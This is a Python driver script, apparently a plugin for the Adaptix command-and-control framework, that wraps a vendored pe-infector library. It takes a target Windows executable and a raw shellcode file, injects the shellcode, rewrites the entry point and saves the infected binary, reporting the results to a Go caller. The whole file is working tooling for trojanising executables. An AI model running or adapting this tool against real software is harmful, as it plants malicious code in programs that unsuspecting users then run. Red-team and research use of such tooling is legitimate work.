#!/usr/bin/env python3
"""Headless PE-infection driver used by the ag_peinfect Adaptix service.

This is a thin, non-interactive wrapper around the vendored ``pe_infector``
package (pe-infector by Ugur Ates). It deliberately avoids the upstream CLI
so the msfvenom / payload-generation code path is never imported or run.

Protocol with pl_infect.go:
    * every stdout line except the last is human-readable progress
      (streamed live into the client's log box);
    * the last line is exactly one machine-readable summary:
          AX_RESULT {"success": true, "output": "...", ...}
      or
          AX_RESULT {"success": false, "error": "..."}

This file lives in the committed runtime/ directory alongside the vendored
pe_infector package and pefile module (see runtime/VENDORED.md); the Go
plugin launches it with PYTHONPATH pointed at that directory.
"""

from __future__ import annotations

import argparse
import json
import os
import sys
import traceback

# Allow launching by absolute path even when PYTHONPATH was not honoured:
# the vendored packages sit next to this file in the runtime directory.
HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)

from pe_infector.infector import PEInfector  # noqa: E402
from pe_infector.models import InjectionMethod, PEInfectorError  # noqa: E402

RESULT_PREFIX = "AX_RESULT "

VALID_METHODS = {m.value: m for m in InjectionMethod}


def emit(summary: dict) -> None:
    """Print the single machine-readable summary line and flush."""
    sys.stdout.write(RESULT_PREFIX + json.dumps(summary) + "\n")
    sys.stdout.flush()


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Headless pe-infector driver")
    parser.add_argument("--target", required=True, help="PE executable to infect")
    parser.add_argument("--shellcode", required=True, help="Raw shellcode .bin")
    parser.add_argument("--output", required=True, help="Where to write the infected PE")
    parser.add_argument(
        "--method",
        default="auto",
        choices=sorted(VALID_METHODS),
        help="Injection strategy (default: auto)",
    )
    return parser.parse_args(argv)


def run(args: argparse.Namespace) -> int:
    for label, path in (("target", args.target), ("shellcode", args.shellcode)):
        if not os.path.isfile(path):
            raise PEInfectorError(f"{label} file not found: {path}")

    injector = PEInfector(args.target)
    injector.load_shellcode_file(args.shellcode)
    injector.inject(method=VALID_METHODS[args.method])
    saved = injector.save(args.output)

    size = os.path.getsize(saved)

    emit(
        {
            "success": True,
            "output": f"Infected PE written to {saved}",
            "method": injector.injection_method or args.method,
            "entry_point_old": hex(injector.original_entry_point),
            "entry_point_new": hex(injector.new_entry_point),
            "size": size,
            "shellcode_length": len(injector.shellcode or b""),
        }
    )
    return 0


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    try:
        return run(args)
    except PEInfectorError as exc:
        emit({"success": False, "error": str(exc)})
        return 1
    except Exception as exc:  # noqa: BLE001 - report anything to the Go caller
        traceback.print_exc(file=sys.stderr)
        emit({"success": False, "error": f"{type(exc).__name__}: {exc}"})
        return 1


if __name__ == "__main__":
    sys.exit(main())
